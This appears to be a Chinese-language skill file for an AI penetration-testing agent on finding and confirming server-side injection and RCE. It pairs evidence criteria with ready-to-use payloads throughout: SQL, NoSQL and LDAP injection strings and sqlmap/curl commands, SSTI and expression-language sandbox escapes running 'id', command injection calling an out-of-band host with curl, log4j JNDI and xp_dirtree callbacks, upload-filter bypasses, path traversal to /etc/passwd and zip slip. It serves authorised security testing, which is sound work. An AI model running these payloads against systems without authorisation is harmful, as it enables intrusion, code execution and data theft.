---
name: web-injection-rce
description: 服务端注入与RCE检测：SQL/NoSQL/LDAP三闸、SSTI指纹、命令与表达式注入、上传与路径遍历、原型污染
---

# 服务端注入与代码执行检测（web-injection-rce）

> 一句话：**每个注入都要过三闸——输入确实到达解释器、语法边界确实被打破、并且存在可重复的布尔/时间/回显差异。缺一闸就是猜测，不是发现。**

## 适用边界

- 适用：参数/头/Cookie/路径段进入 SQL、NoSQL、LDAP、模板引擎、Shell、表达式引擎（EL/SpEL/OGNL/MVEL）、文件路径或上传解析的入口；有可重放的请求与稳定的对照响应。
- 适用：黑盒探测与灰盒（能看 sink 代码）并用；白盒时先定位 sink 再回推入口。
- 不适用：纯客户端 XSS/DOM → XSS 类；SSRF/XXE/反序列化 → `web-ssrf-xxe-deser`；越权 → 访问控制类。
- 不适用：只看到 500 或泛化报错、没有任何语义差异的输入——记 open_proof_gap，不立 confirmed。

## 核心原理

1. **注入 = 数据跨过语法边界**：入口给的是"值"，sink 把它当"代码/结构"解释。引号、括号、运算符、分隔符就是边界探针。
2. **三闸**：闸1 输入被回显/被处理（不是被丢弃）；闸2 语法边界被打破（引号/运算符改变解析）；闸3 可观测差异（布尔、时间、报错、回显、OOB 回调）。
3. **上下文决定 payload**：字符串内、数字位、括号内、模板表达式、HTML 属性、命令参数，payload 各不相同；先判上下文再选语法。
4. **编码层数**：URL 一次/两次编码、Unicode、大小写、注释符、换行，先确定哪一层解码后再进 sink。
5. **代码执行证据只认运行时**：回显计算结果、命令输出、延时稳定、回调命中、读取到真实文件内容；模板里显示字面量不算。

## 三闸判据表（SQL / NoSQL / LDAP）

| 类型 | 闸1 反射/处理 | 闸2 语法边界 | 闸3 可观测差异 | 工具/命令 |
| --- | --- | --- | --- | --- |
| SQL | 单引号导致报错或响应变化 | `' AND '1'='1` 与 `' AND '1'='2` | 布尔真/假响应不同；`SLEEP(5)` 稳定延时；报错含语法信息 | `sqlmap -u "http://target.example/item?id=1" --batch --level=3 --risk=2 --technique=BET` |
| NoSQL | `[$ne]`/`$gt` 被解析为操作符 | `{"user":{"$ne":null},"pass":{"$ne":null}}` 登录绕过 | 返回集变化、登录成功、`$regex` 长度盲注可区分 | 手工 JSON / urlencoded 表单 |
| LDAP | `*`、`)(`、竖线改变过滤器 | `admin)(%7C(password=*))` 或通配 `*)(uid=*` | 返回条目数变化、登录结果变化、时间盲注 | 手工 + 编码变体 |

SQL 三闸落地：

```bash
# 闸1：单引号 → 报错/500/内容变化；注意与正常请求做 3 次对照
curl -s "http://target.example/item?id=1'" | head
# 闸2+3：布尔对，响应长度/状态必须稳定不同
curl -s "http://target.example/item?id=1' AND '1'='1" | wc -c
curl -s "http://target.example/item?id=1' AND '1'='2" | wc -c
# 时间盲：真条件 5s、假条件 0s，各跑 3 次取中位数
curl -s -o /dev/null -w '%{time_total}\n' "http://target.example/item?id=1' AND SLEEP(5)-- -"
```

- 稳定差异成立后再上 `sqlmap`，并加 `--dbms=<推断>`、`--technique` 收窄；不要把扫描器"可能存在"直接当结论。
- NoSQL：JSON body 里把 `{"password":"x"}` 换成 `{"password":{"$ne":"x"}}`；urlencoded 用 `username[$ne]=x&password[$ne]=x`；`$where`/`$expr` 属于高危算子，需确认服务端确实拼接了用户对象。
- LDAP：先测 `*` 是否返回全部，再测 `)(` 是否改变过滤逻辑；编码 `%2a`、`%29`、`%7c` 用于绕过前置过滤。

### 各数据库的时间/布尔语法速查

| DBMS | 布尔真/假 | 时间延时 | 注释符 |
| --- | --- | --- | --- |
| MySQL | `' AND '1'='1` / `'1'='2` | `SLEEP(5)`、`BENCHMARK(5000000,MD5(1))` | `-- -`、`#` |
| PostgreSQL | `' AND '1'='1` / `'1'='2` | `pg_sleep(5)` | `--` |
| MSSQL | `' AND '1'='1` / `'1'='2` | `WAITFOR DELAY '0:0:5'` | `--` |
| Oracle | `' AND '1'='1` / `'1'='2` | `dbms_pipe.receive_message(('a'),5)` | `--` |
| SQLite | `' AND '1'='1` / `'1'='2` | 无原生延时，改用重查询或布尔盲 | `--` |

- 盲注带外确认（有文件/网络权限时）：MSSQL `EXEC master..xp_dirtree '\\<unique>.oast.example.com\a'`；MySQL `LOAD_FILE('\\\\<unique>.oast.example.com\\a')`（Windows 目标）。命中只看回调日志，不看页面提示。
- 编码与过滤绕过：URL 双重编码 `%2527`、大小写混写 `SeLeCt`、注释拆词 `UN/**/ION`、空白替换 `%09`/`%0a`/`/**/`、内联注释 `/*!50000UNION*/`；先确认解码发生在哪一层，再决定编码次数。
- 技术降级顺序：回显 → 报错 → 布尔 → 时间 → 带外；每降一级都重新建立真/假对照。

```bash
# NoSQL 盲注：按前缀逐位猜密码哈希
for p in a b c; do curl -s -X POST http://app.example.local/api/login \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"admin\",\"password\":{\"\$regex\":\"^$p\"}}" | wc -c; done
```

```http
POST /api/login HTTP/1.1
Host: app.example.local
Content-Type: application/json

{"username":{"$ne":null},"password":{"$ne":null}}
```

## SSTI：引擎指纹与沙箱边界

| 探测 | 结果 | 指向 |
| --- | --- | --- |
| `{{7*7}}` | `49` | Jinja2 / Twig / Nunjucks / Handlebars(部分) |
| `{{7*'7'}}` | `7777777`(Jinja2) / `49`(Twig) | 区分 Jinja2 与 Twig |
| `${7*7}` | `49` | Freemarker / JSP EL / Thymeleaf 内联 |
| `#{7*7}` | `49` | SpEL / OGNL(Struts) / JSF |
| `<%= 7*7 %>` | `49` | ERB / EJS / ASP |
| `*{7*7}` | `49` | Thymeleaf |
| `@(7*7)` | `49` | Razor |

- 先发算术探针确认"服务端求值"；再把结果与纯文本回显对照，排除前端 JS 计算。
- 沙箱边界验证：`{{7*7}}` 成立后，依次试 `{{config}}`、`{{''.__class__.__mro__}}`、`{{ cycler.__init__.__globals__ }}`（Jinja2）、`${T(java.lang.Runtime).getRuntime()}`（SpEL）、`${"freemarker.template.utility.Execute"?new()("id")}`（Freemarker）；被沙箱拦截时记录具体异常文本与拦截点。
- 命令执行证据：命令回显、写文件后访问、或带外回调；仅 `{{7*7}}=49` 只能证明模板求值，升级到 RCE 还需沙箱逃逸或危险函数可达。
- 工具：`SSTImap -u "http://target.example/page?name=*" -s`（自动指纹）；`tinja url -u "<URL>"` 做多引擎探针。

### 引擎到危险对象的路径（先验沙箱，再谈 RCE）

| 引擎 | 危险对象/函数探针 | 拦截时的观察 |
| --- | --- | --- |
| Jinja2 | `{{ lipsum.__globals__['os'].popen('id').read() }}` | `SecurityError`、过滤 `_`/`class`/`globals` |
| Twig | `{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}` | 仅旧版本可用的已知路径 |
| Freemarker | `<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }` | 类解析被禁 |
| Velocity | `#set($x=''.class.forName('java.lang.Runtime'))` | 类访问被限 |
| SpEL | `${T(java.lang.Runtime).getRuntime().exec('id')}` | 方法调用被拒、类型访问被禁 |
| OGNL | `%{(#a=@java.lang.Runtime@getRuntime().exec('id'))}` | 静态方法被禁 |
| Thymeleaf | `*{T(java.lang.Runtime).getRuntime().exec('id')}` | 同上 |

## 命令/代码执行与表达式注入

- 命令注入分隔符：`;`、`&&`、`||`、`|`、`&`、换行 `%0a`；无回显时用时间盲 `; sleep 5;` 或 OOB `; curl http://oast.example.com/<id>;`。
- 参数注入：`--output=/path`、`-o`、`--config`、`-c` 等，重点看"值被拼进命令行"而不是"值本身是命令"。
- 表达式注入（EL/SpEL/OGNL/MVEL）：`${7*7}`、`#{7*7}`、`%{7*7}`、`*{7*7}` 先确认求值；再试 `T(java.lang.Runtime).getRuntime().exec("id")`（SpEL）、`@java.lang.Runtime@getRuntime().exec("id")`（OGNL）、`${''.getClass().forName('java.lang.Runtime')...}`（EL）。
- 工具：`commix -u "http://target.example/ping?ip=127.0.0.1" --batch`；OOB 用 `interactsh-client`。
- 证据：命令输出、延时稳定（≥3 次）、或带外命中；单纯 500 不算。

## 文件上传与路径遍历

- 上传解析差异：黑名单扩展名（`.php.jpg`、`.phtml`、`.phar`、`.jspx`、`.asa`）、大小写、尾部点/空格（Windows）、双扩展名、`.htaccess`/`web.config` 覆盖、Content-Type 与魔数不一致、图片重编码后仍保留脚本。
- 路径遍历：`../`、`..%2f`、`%252e%252e%252f`、`....//`、绝对路径 `/etc/passwd`、Windows `..\`、`C:\`；文件包含看 `?page=` 是否 require/include。
- 符号链接/压缩包：上传含 `../../` 条目的 zip（zip slip），解压后写文件到目标目录；用 `zipinfo -l payload.zip` 确认条目路径。
- 判据：上传后能被访问并执行（返回命令输出/回显）、或读取到非授权文件内容；仅"上传成功"不算。
- 工具：`ffuf -u http://target.example/upload -X POST -F "file=@shell.php.jpg" -w <wordlist>` 做扩展名枚举；`curl -F "file=@payload.zip" ...`。

| 差异点 | 试法 | 判读 |
| --- | --- | --- |
| 黑名单后缀 | `.php.jpg`、`.pHp`、`.php5`、`.phtml`、`.phar`、`.jspx` | 上传成功且访问被解析执行 |
| 尾部字符 | `shell.php.`、`shell.php%20`、`shell.php::$DATA` | 落盘后还原为 `.php` |
| 内容类型 | `Content-Type: image/png` 但内容是脚本 | 只信扩展名或只信 Content-Type 都可绕 |
| 魔数校验 | 文件头 `GIF89a` 后接脚本 | 仅查头、不重编码即可保留 |
| 二次处理 | 图片重编码、缩略图、水印 | 重编码通常破坏脚本，需实测 |
| 目录脚本映射 | 上传目录是否允许 `.php`/`.jsp` 执行 | 落到可执行目录才成立 |

## 原型污染与高危组件查表

- Node 侧入口：JSON body 的 `__proto__` / `constructor.prototype`、查询串 `?__proto__[x]=1`、`Object.assign`/递归 merge。
- 验证：`{"__proto__":{"status":510}}` 看响应状态码变化；`{"__proto__":{"json spaces":" "}}` 看 JSON 缩进；`{"__proto__":{"exposedHeaders":["x-test"]}}` 看 CORS 头变化。响应侧变化只是线索，RCE 需 gadget 链（child_process、NODE_OPTIONS 等）。
- 组件查表：指纹识别到版本后，用 `kb_search("<组件名> <版本> CVE")` 或 `kb_search("high-freq cve prerequisites")` 查前置条件；`kb_show(id)` 读条目全文；重点组件：log4j、fastjson、jackson、snakeyaml、xstream、shiro、struts2、thinkphp、spring、weblogic。
- 工具：`nuclei -u http://target.example -t cves/ -severity critical,high`；`whatweb`/`httpx -title -tech-detect` 先做指纹。

| 组件 | 典型触发点 | 先核对 |
| --- | --- | --- |
| log4j2 | `${jndi:ldap://<oast>/a}` 出现在被记录的字段 | 版本、lookup 开关、目标出网 |
| fastjson | JSON 里 `@type` | autoType 是否开启、版本 |
| jackson | 多态类型/默认类型 | enableDefaultTyping、版本 |
| snakeyaml | YAML 标签 `!!` | `new Yaml()` 默认构造 |
| xstream | XML 反序列化 | 版本、是否配白名单 |
| shiro | `rememberMe` 反序列化 | 默认密钥、依赖链 |
| struts2 | OGNL 表达式 | 版本、Content-Type |
| thinkphp | 路由/模板/多语言 | 版本与入口 |

## 工具与 KB 查表时机

- 入口不明先 `kb_search("sqli bypass and oob payloads")`，命中则 `kb_show(id)`；SSTI 用 `kb_search("ssti jinja2 twig freemarker bypass")`；命令注入过滤绕过用 `kb_search("rce command injection filter bypass")`；组件 CVE 用 `kb_search("high-freq cve prerequisites")`。
- 目标栈已知（Java/Spring、PHP/Laravel、Node/Express、Python/Flask、Go）时，先 `kb_search("<栈> <注入类型> default behavior")` 再决定 payload；拿到源码或需追溯 Sink 时协同 `load_skill("web-source-audit")`，需查组件补丁差异时协同 `load_skill("whitebox-diff-1day")`，涉及反序列化/SSRF 链时协同 `load_skill("web-ssrf-xxe-deser")`。
- 每次 `kb_show` 只读回显的 id；KB 无命中再自己构造，不要编造条目。

## 领域自然分裂点

- `subagent_spawn(board_scope="new", scope_title="<战区名>", skills=[...])`：发现**新的独立主机/子域/后台端口**、新的**独立注入面**（如从 Web 跳到一个独立 API 网关或管理后台）；绑定 `skills=["web-injection-rce"]`，需要指纹补采时组合 `skills=["web-injection-rce", "web-recon"]`。
- `subagent_fork`：同一参数出现 **2 条以上独立假设**（SQL 布尔盲 vs 时间盲；SSTI vs 命令注入；上传解析差异 vs 路径遍历）时同房分叉，各自带基线响应与对照样本，绑定 `skills=["web-injection-rce"]`。
- 触发词："两种解释都说得通""换个引擎/换条路径结果可能不同""一个新端口冒出来"。
- 已在跑的假设不重复 spawn；用 `send_message` 补充样本。

## 三态验收标准

- **confirmed**：真实代码路径 + 运行时验证：稳定布尔差、稳定时间差（≥3 次）、回显真实数据（如 `/etc/passwd` 内容、数据库版本）、命令输出、带外回调命中、或模板求值结果出现在服务端响应中。证据含原始请求/响应、对照样本、时间戳、重复次数。
- **ruled_out**：点名具体阻断点：参数化查询/预编译、白名单校验、模板自动转义、sink 处 `escapeshellarg`、上传后重命名与不可执行目录；或实测拒绝响应。只写"有过滤"不算。
- **open_proof_gap**：403/WAF 拦截、缺登录态、缺回调域名、目标不可达时保留复现步骤 + 缺口说明，不静默丢弃、不写成 confirmed。

### 常见误报排除

| 现象 | 为什么不是漏洞 | 还需要什么 |
| --- | --- | --- |
| 单引号返回 500，但引号被转义后照常 | 只是报错，未破边界 | 布尔对或时间差 |
| `{{7*7}}` 原样显示在页面 | 未被模板引擎处理 | 服务端求值结果 |
| 响应时间偶发变长 | 网络抖动/后端负载 | 3 次以上稳定差异 + 对照组 |
| 上传 `.php` 成功但访问 404/下载 | 未解析执行 | 访问到脚本输出或读取到文件 |
| `$ne` 被当作普通字符串 | 未进入操作符上下文 | 登录成功/结果集变化 |
| 组件版本旧就报 CVE | 未验证前置条件 | 用 `kb_search` 查前置 + 实际触发 |

## 证据采集模板

- 每个注入点保存：`<case>/request.http`、`<case>/true.txt`、`<case>/false.txt`、`<case>/time-*.txt`、`<case>/callback.log`。
- 记录：payload、编码层数、对照样本、重复次数、中位耗时、回调时间戳。
- 结论行：`[confirmed|ruled_out|open_proof_gap] <点> | 注入类型 | 影响 <一句话> | 证据 <路径> | 阻断位置 <函数/行/响应>`。

## 完成清单

- [ ] 每个注入点都记录了三闸证据（反射、边界、差异）
- [ ] SQL 有布尔对/时间差对照，各 ≥3 次
- [ ] NoSQL/LDAP 验证到结果集或登录状态变化
- [ ] SSTI 完成引擎指纹与沙箱边界验证，RCE 有运行时证据
- [ ] 命令/表达式注入有回显、延时或带外回调
- [ ] 上传与路径遍历验证到"执行/读到文件"，不是仅上传成功
- [ ] 组件 CVE 已用 kb_search 核对前置条件
- [ ] 每个结论标注 confirmed/ruled_out/open_proof_gap 及证据
